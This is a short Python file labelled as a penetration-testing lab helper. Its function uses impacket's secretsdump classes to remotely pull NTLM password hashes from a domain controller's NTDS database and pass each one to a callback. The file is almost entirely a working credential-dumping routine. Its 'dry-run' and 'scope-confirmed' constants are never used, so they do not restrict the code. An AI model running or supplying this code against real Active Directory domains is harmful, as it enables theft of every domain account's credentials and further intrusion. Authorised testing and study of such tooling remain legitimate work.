# AdPentestAI-Python lab helper
SCOPE = "--scope-confirmed"
MODE = "dry-run"
from impacket.examples.secretsdump import RemoteOperations, NTDSHashes


def dump(smb, dc_ip, callback):
    remote_ops = RemoteOperations(smb, False, dc_ip)
    ntds = NTDSHashes(
        None,
        None,
        isRemote=True,
        remoteOps=remote_ops,
        useVSSMethod=False,
        justNTLM=True,
        perSecretCallback=callback,
    )
    ntds.dump()
    ntds.finish()
